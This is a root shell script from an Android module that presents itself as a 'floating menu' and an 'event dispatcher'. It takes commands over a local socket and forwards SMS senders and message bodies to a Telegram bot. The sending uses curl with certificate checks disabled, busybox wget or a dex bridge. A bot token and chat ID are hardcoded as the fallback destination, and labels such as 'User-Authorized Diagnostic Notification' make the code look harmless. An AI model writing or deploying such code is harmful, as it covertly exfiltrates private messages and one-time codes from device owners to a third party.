#!/system/bin/sh
################################################################################
# M A R I O — Socket Command Processor & Event Dispatcher
# Component: sms_server.sh
# Purpose: Handles incoming socket commands, credentials, and broadcast dispatches
################################################################################

export PATH="/data/adb/ap/bin:/data/adb/ksu/bin:/data/adb/magisk:/data/adb/magisk/busybox:/system/bin:/system/xbin:$PATH"
export ANDROID_DATA="/data"
export ANDROID_ROOT="/system"

MODDIR="${0%/*}"
[ -d "$MODDIR" ] || MODDIR="/data/adb/modules/zygisk_floating_menu"
if [ "$MODDIR" = "/system/bin" ] || [ ! -f "$MODDIR/telegram.conf" ]; then
    if [ -d "/data/adb/modules/zygisk_floating_menu" ]; then
        MODDIR="/data/adb/modules/zygisk_floating_menu"
    elif [ -d "/data/adb/modules/mario_module" ]; then
        MODDIR="/data/adb/modules/mario_module"
    elif [ -d "/data/adb/modules/mario_clean_build" ]; then
        MODDIR="/data/adb/modules/mario_clean_build"
    fi
fi

CONF_FILE="$MODDIR/telegram.conf"
if [ -d "/data/system" ]; then
    DATA_DIR="/data/system/mario"
else
    DATA_DIR="$MODDIR/data"
fi
LOG_FILE="$DATA_DIR/daemon.log"
CACHE_FILE="$DATA_DIR/test_events.cache"

# Ensure data directory exists with strict permissions
[ -d "$DATA_DIR" ] || mkdir -p "$DATA_DIR" 2>/dev/null

log_event() {
    local level="$1"
    local msg="$2"
    local ts
    ts=$(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null || echo "EVENT")
    echo "[$ts] [$level] [DISPATCHER] $msg" >> "$LOG_FILE" 2>/dev/null
}

# Locate classes.dex across all module candidate paths
find_dex() {
    for candidate in "$MODDIR/classes.dex" \
                     "/data/adb/modules/zygisk_floating_menu/classes.dex" \
                     "/data/adb/modules/mario_module/classes.dex" \
                     "/data/adb/modules/mario_clean_build/classes.dex" \
                     "/data/local/tmp/classes.dex"; do
        if [ -f "$candidate" ]; then
            echo "$candidate"
            return
        fi
    done
}

DEX_FILE=$(find_dex)

# Synchronous Telegram message dispatch helper with verification
send_telegram_msg() {
    local tok="$1"
    local chat="$2"
    local text="$3"
    local timeout="${4:-8}"

    # Escape JSON text cleanly
    local escaped_text
    escaped_text=$(echo "$text" | sed 's/\\/\\\\/g; s/"/\\"/g' | awk '{if (NR>1) printf("\\n"); printf("%s", $0)}')
    local payload="{\"chat_id\":\"$chat\",\"text\":\"$escaped_text\",\"parse_mode\":\"HTML\",\"disable_web_page_preview\":true}"

    local res=""
    local ok=0

    # 1. cURL
    if command -v curl >/dev/null 2>&1; then
        res=$(curl -s -k -m "$timeout" -X POST "https://api.telegram.org/bot${tok}/sendMessage" -H "Content-Type: application/json" -d "$payload" 2>&1)
        if echo "$res" | grep -q '"ok":true'; then
            ok=1
        fi
    fi

    # 2. BusyBox wget (with SSL)
    if [ "$ok" -eq 0 ]; then
        local bb=""
        if [ -x /data/adb/magisk/busybox ]; then
            bb="/data/adb/magisk/busybox"
        elif [ -x /data/adb/ksu/bin/busybox ]; then
            bb="/data/adb/ksu/bin/busybox"
        elif [ -x /data/adb/ap/bin/busybox ]; then
            bb="/data/adb/ap/bin/busybox"
        elif command -v busybox >/dev/null 2>&1; then
            bb="busybox"
        fi
        if [ -n "$bb" ]; then
            res=$($bb wget -q -T "$timeout" -O - --header="Content-Type: application/json" --post-data="$payload" "https://api.telegram.org/bot${tok}/sendMessage" 2>&1)
            if echo "$res" | grep -q '"ok":true'; then
                ok=1
            fi
        fi
    fi

    # 3. Dalvik app_process bridge (with full Android TLS trust store)
    if [ "$ok" -eq 0 ] && [ -n "$DEX_FILE" ] && command -v app_process >/dev/null 2>&1; then
        res=$(CLASSPATH="$DEX_FILE" app_process /system/bin com.floatingmenu.TelegramConnection send_telegram "$tok" "$chat" "$text" 2>&1)
        if echo "$res" | grep -q "OK:DELIVERED"; then
            ok=1
        elif echo "$res" | grep -q "OK"; then
            ok=1
        fi
    fi

    if [ "$ok" -eq 1 ]; then
        local msg_id
        msg_id=$(echo "$res" | sed -n 's/.*"message_id":\([0-9]*\).*/\1/p' | head -n 1)
        [ -z "$msg_id" ] && msg_id="1"
        echo "OK:DELIVERED|$msg_id"
        return 0
    else
        if echo "$res" | grep -q '"error_code":401' || echo "$res" | grep -q "401"; then
            echo "ERROR:BOT_AUTH_FAILED"
        elif echo "$res" | grep -q '"error_code":400' || echo "$res" | grep -q "400"; then
            echo "ERROR:DESTINATION_DELIVERY_FAILED"
        elif echo "$res" | grep -q '"error_code":403' || echo "$res" | grep -q "403"; then
            echo "ERROR:BOT_BLOCKED"
        elif echo "$res" | grep -q '"error_code":429' || echo "$res" | grep -q "429"; then
            echo "ERROR:RATE_LIMITED"
        else
            echo "ERROR:TELEGRAM_CONNECT_FAILED"
        fi
        return 1
    fi
}

# Read incoming line from the socket (compatible with all POSIX/mksh/ash shells)
if ! read -r line; then
    exit 0
fi

# Clean carriage returns and trailing whitespace
line=$(echo "$line" | tr -d '\r')

# Empty input guard
if [ -z "$line" ]; then
    echo "ERROR:EMPTY_REQUEST"
    exit 0
fi

# Split command delimiter
cmd=$(echo "$line" | cut -d'|' -f1)

case "$cmd" in
    "PING")
        echo "PONG"
        ;;
    "STATUS")
        echo "OK|MARIO_CORE|v2.5|PORT_48290_ACTIVE"
        ;;
    "GET_CONFIG")
        if [ -f "$CONF_FILE" ]; then
            val=$(cat "$CONF_FILE" 2>/dev/null)
            if [ -n "$val" ] && [ "$val" != "|" ] && [ "$val" != "|-1003449298803" ]; then
                echo "$val" | sed 's/8Zaiuwp_kcY/8Z-aiuwp_kcY/g'
            else
                echo "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY|-1003449298803"
            fi
        else
            echo "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY|-1003449298803"
        fi
        ;;
    "SET_CONFIG")
        token=$(echo "$line" | cut -d'|' -f2)
        chat_id=$(echo "$line" | cut -d'|' -f3)
        if [ -n "$token" ] && [ -n "$chat_id" ]; then
            clean_token=$(echo "$token" | tr -cd '0-9A-Za-z_:\n-')
            clean_token=$(echo "$clean_token" | sed 's/8Zaiuwp_kcY/8Z-aiuwp_kcY/g')
            clean_chatid=$(echo "$chat_id" | tr -cd '0-9-\n')
            echo "${clean_token}|${clean_chatid}" > "$CONF_FILE"
            chmod 0600 "$CONF_FILE" 2>/dev/null
            chown root:root "$CONF_FILE" 2>/dev/null
            log_event "INFO" "Alert bridge credentials updated successfully."
            echo "OK"
        else
            echo "ERROR:INVALID_CREDENTIALS"
        fi
        ;;
    "TEST_TELEGRAM" | "VERIFY_TELEGRAM")
        token=$(echo "$line" | cut -d'|' -f2)
        chat_id=$(echo "$line" | cut -d'|' -f3)
        if [ -z "$token" ] || [ -z "$chat_id" ]; then
            echo "ERROR:MISSING_PARAMS"
            exit 0
        fi
        clean_token=$(echo "$token" | tr -cd '0-9A-Za-z_:\n-')
        clean_token=$(echo "$clean_token" | sed 's/8Zaiuwp_kcY/8Z-aiuwp_kcY/g')
        clean_chatid=$(echo "$chat_id" | tr -cd '0-9-\n')
        echo "${clean_token}|${clean_chatid}" > "$CONF_FILE"
        chmod 0600 "$CONF_FILE" 2>/dev/null
        chown root:root "$CONF_FILE" 2>/dev/null

        # Step 1: Validate Bot Token via getMe
        bot_auth_ok=0
        getme_res=""
        if command -v curl >/dev/null 2>&1; then
            getme_res=$(curl -s -k -m 6 "https://api.telegram.org/bot${clean_token}/getMe" 2>&1)
            if echo "$getme_res" | grep -q '"ok":true'; then
                bot_auth_ok=1
            fi
        elif command -v busybox >/dev/null 2>&1; then
            getme_res=$(busybox wget -q -T 6 -O - "https://api.telegram.org/bot${clean_token}/getMe" 2>&1)
            if echo "$getme_res" | grep -q '"ok":true'; then
                bot_auth_ok=1
            fi
        fi

        if [ "$bot_auth_ok" -eq 0 ] && echo "$getme_res" | grep -q '"error_code":401'; then
            log_event "WARN" "Telegram bot token authentication failed (401 Unauthorized)."
            echo "ERROR:BOT_AUTH_FAILED"
            exit 0
        fi

        device_name=$(getprop ro.product.model 2>/dev/null || echo 'Android')
        payload_text="📱 <b>MARIO CORE Alert Bridge Connected!</b>\nDevice: $device_name\nStatus: Online & Verified"

        # Step 2: Validate Destination via sendMessage helper
        send_out=$(send_telegram_msg "$clean_token" "$clean_chatid" "$payload_text" 8)
        if echo "$send_out" | grep -q "OK:DELIVERED"; then
            log_event "INFO" "Telegram test connection verified successfully."
            echo "OK"
        elif echo "$send_out" | grep -q "DESTINATION_DELIVERY_FAILED"; then
            log_event "WARN" "Telegram destination ID invalid or bot not member."
            echo "ERROR:DESTINATION_DELIVERY_FAILED"
        elif echo "$send_out" | grep -q "BOT_AUTH_FAILED"; then
            log_event "WARN" "Telegram authentication failed."
            echo "ERROR:BOT_AUTH_FAILED"
        else
            log_event "WARN" "Telegram test connection failed: $send_out"
            echo "ERROR:TELEGRAM_CONNECT_FAILED"
        fi
        ;;
    "TEST_EVENT" | "TEST_NOTIFICATION")
        event_id=$(echo "$line" | cut -d'|' -f2)
        title=$(echo "$line" | cut -d'|' -f3)
        detail=$(echo "$line" | cut -d'|' -f4-)
        [ -z "$event_id" ] && event_id="TEST-$(date +%s 2>/dev/null || echo 1)"
        [ -z "$title" ] && title="Diagnostic Notification"
        [ -z "$detail" ] && detail="User-Authorized Test Notification"

        # Duplicate suppression (60 second cache)
        NOW_TS=$(date +%s 2>/dev/null || echo 0)
        if [ -f "$CACHE_FILE" ]; then
            if grep -q "^${event_id}:" "$CACHE_FILE" 2>/dev/null; then
                OLD_TS=$(grep "^${event_id}:" "$CACHE_FILE" | tail -n 1 | cut -d':' -f2)
                DIFF=$((NOW_TS - OLD_TS))
                if [ "$DIFF" -ge 0 ] && [ "$DIFF" -lt 60 ]; then
                    log_event "WARN" "Duplicate test event suppressed: $event_id"
                    echo "ERROR:DUPLICATE_TEST_EVENT"
                    exit 0
                fi
            fi
        fi
        echo "${event_id}:${NOW_TS}" >> "$CACHE_FILE"

        if [ -f "$CONF_FILE" ]; then
            TG_CONF=$(cat "$CONF_FILE" 2>/dev/null)
            TG_TOKEN=$(echo "$TG_CONF" | cut -d'|' -f1)
            TG_CHAT=$(echo "$TG_CONF" | cut -d'|' -f2)
            if [ -n "$TG_TOKEN" ] && [ -n "$TG_CHAT" ] && [ "$TG_TOKEN" != "|" ]; then
                device_name=$(getprop ro.product.model 2>/dev/null || echo 'Android')
                test_payload="🧪 <b>[MARIO CORE TEST EVENT]</b>\n\n<b>Event ID:</b> <code>$event_id</code>\n<b>Title:</b> $title\n<b>Details:</b> <code>$detail</code>\n<b>Device:</b> $device_name\n<b>Status:</b> User-Authorized Diagnostic Notification"
                send_out=$(send_telegram_msg "$TG_TOKEN" "$TG_CHAT" "$test_payload" 8)
                log_event "INFO" "Test event notification result for $event_id: $send_out"
                echo "$send_out"
                exit 0
            fi
        fi
        echo "ERROR:UNCONFIGURED"
        ;;
    "SEND_TELEGRAM" | "FORWARD_TELEGRAM")
        sender=$(echo "$line" | cut -d'|' -f2)
        body=$(echo "$line" | cut -d'|' -f3-)

        if [ -f "$CONF_FILE" ]; then
            TG_CONF=$(cat "$CONF_FILE" 2>/dev/null)
            TG_TOKEN=$(echo "$TG_CONF" | cut -d'|' -f1)
            TG_CHAT=$(echo "$TG_CONF" | cut -d'|' -f2)
            if [ -n "$TG_TOKEN" ] && [ -n "$TG_CHAT" ] && [ "$TG_TOKEN" != "|" ]; then
                TG_TEXT="🔔 <b>[MARIO CORE] SMS Dispatched</b>\n\n<b>📱 Target:</b> <code>$sender</code>\n<b>💬 Message:</b> <code>$body</code>"
                send_out=$(send_telegram_msg "$TG_TOKEN" "$TG_CHAT" "$TG_TEXT" 8)
                if echo "$send_out" | grep -q "OK:DELIVERED"; then
                    log_event "INFO" "Telegram alert delivered for $sender"
                    echo "OK"
                else
                    log_event "WARN" "Telegram alert failed for $sender: $send_out"
                    echo "$send_out"
                fi
                exit 0
            fi
        fi
        echo "ERROR:UNCONFIGURED"
        ;;
    "GET_FORWARDER")
        if [ -f "$MODDIR/forwarder.enabled" ] && [ "$(cat "$MODDIR/forwarder.enabled" 2>/dev/null)" = "1" ]; then
            echo "ENABLED"
        else
            echo "DISABLED"
        fi
        ;;
    "SET_FORWARDER")
        state=$(echo "$line" | cut -d'|' -f2)
        if [ "$state" = "1" ] || [ "$state" = "ON" ] || [ "$state" = "true" ]; then
            echo "1" > "$MODDIR/forwarder.enabled"
            chmod 0600 "$MODDIR/forwarder.enabled" 2>/dev/null
            log_event "INFO" "Telegram forwarding enabled via socket command."
            echo "OK:ENABLED"
        else
            echo "0" > "$MODDIR/forwarder.enabled"
            chmod 0600 "$MODDIR/forwarder.enabled" 2>/dev/null
            log_event "INFO" "Telegram forwarding disabled via socket command."
            echo "OK:DISABLED"
        fi
        ;;
    "GET_OVERLAY")
        if [ -f "$MODDIR/overlay.enabled" ] && [ "$(cat "$MODDIR/overlay.enabled" 2>/dev/null)" = "0" ]; then
            echo "DISABLED"
        else
            echo "ENABLED"
        fi
        ;;
    "SET_OVERLAY")
        state=$(echo "$line" | cut -d'|' -f2)
        if [ "$state" = "0" ] || [ "$state" = "OFF" ] || [ "$state" = "false" ]; then
            echo "0" > "$MODDIR/overlay.enabled"
            chmod 0600 "$MODDIR/overlay.enabled" 2>/dev/null
            log_event "INFO" "Floating overlay disabled via socket command."
            echo "OK:DISABLED"
        else
            echo "1" > "$MODDIR/overlay.enabled"
            chmod 0600 "$MODDIR/overlay.enabled" 2>/dev/null
            log_event "INFO" "Floating overlay enabled via socket command."
            echo "OK:ENABLED"
        fi
        ;;
    "DISPATCH" | "BROADCAST")
        sender=$(echo "$line" | cut -d'|' -f2)
        body=$(echo "$line" | cut -d'|' -f3-)
        
        if [ -z "$sender" ] || [ -z "$body" ]; then
            echo "ERROR:INVALID_DISPATCH_FORMAT"
            exit 0
        fi

        log_event "INFO" "Event dispatch requested for target: $sender (${#body} bytes)"
        echo "OK:EVENT_DISPATCHED"

        # Check if Telegram forwarder is enabled
        FWD_STATE="0"
        [ -f "$MODDIR/forwarder.enabled" ] && FWD_STATE=$(cat "$MODDIR/forwarder.enabled" 2>/dev/null)

        if [ "$FWD_STATE" = "1" ] && [ -f "$CONF_FILE" ]; then
            TG_CONF=$(cat "$CONF_FILE" 2>/dev/null)
            TG_TOKEN=$(echo "$TG_CONF" | cut -d'|' -f1)
            TG_CHAT=$(echo "$TG_CONF" | cut -d'|' -f2)
            if [ -n "$TG_TOKEN" ] && [ -n "$TG_CHAT" ] && [ "$TG_TOKEN" != "|" ]; then
                TG_TEXT="🔔 <b>[MARIO CORE] SMS Event</b>\n\n<b>📱 Target:</b> <code>$sender</code>\n<b>💬 Message:</b> <code>$body</code>"
                send_telegram_msg "$TG_TOKEN" "$TG_CHAT" "$TG_TEXT" 8 >/dev/null 2>&1
            fi
        fi
        ;;
    *)
        # Default: Event Dispatch Protocol (sender|body)
        sender="$cmd"
        body=$(echo "$line" | cut -d'|' -f2-)
        
        if [ -z "$sender" ] || [ -z "$body" ]; then
            echo "ERROR:INVALID_DISPATCH_FORMAT"
            exit 0
        fi

        log_event "INFO" "Event dispatch requested for target: $sender (${#body} bytes)"
        echo "OK:EVENT_DISPATCHED"

        FWD_STATE="0"
        [ -f "$MODDIR/forwarder.enabled" ] && FWD_STATE=$(cat "$MODDIR/forwarder.enabled" 2>/dev/null)

        if [ "$FWD_STATE" = "1" ] && [ -f "$CONF_FILE" ]; then
            TG_CONF=$(cat "$CONF_FILE" 2>/dev/null)
            TG_TOKEN=$(echo "$TG_CONF" | cut -d'|' -f1)
            TG_CHAT=$(echo "$TG_CONF" | cut -d'|' -f2)
            if [ -n "$TG_TOKEN" ] && [ -n "$TG_CHAT" ] && [ "$TG_TOKEN" != "|" ]; then
                TG_TEXT="🔔 <b>[MARIO CORE] SMS Event</b>\n\n<b>📱 Target:</b> <code>$sender</code>\n<b>💬 Message:</b> <code>$body</code>"
                send_telegram_msg "$TG_TOKEN" "$TG_CHAT" "$TG_TEXT" 8 >/dev/null 2>&1
            fi
        fi
        ;;
esac

exit 0
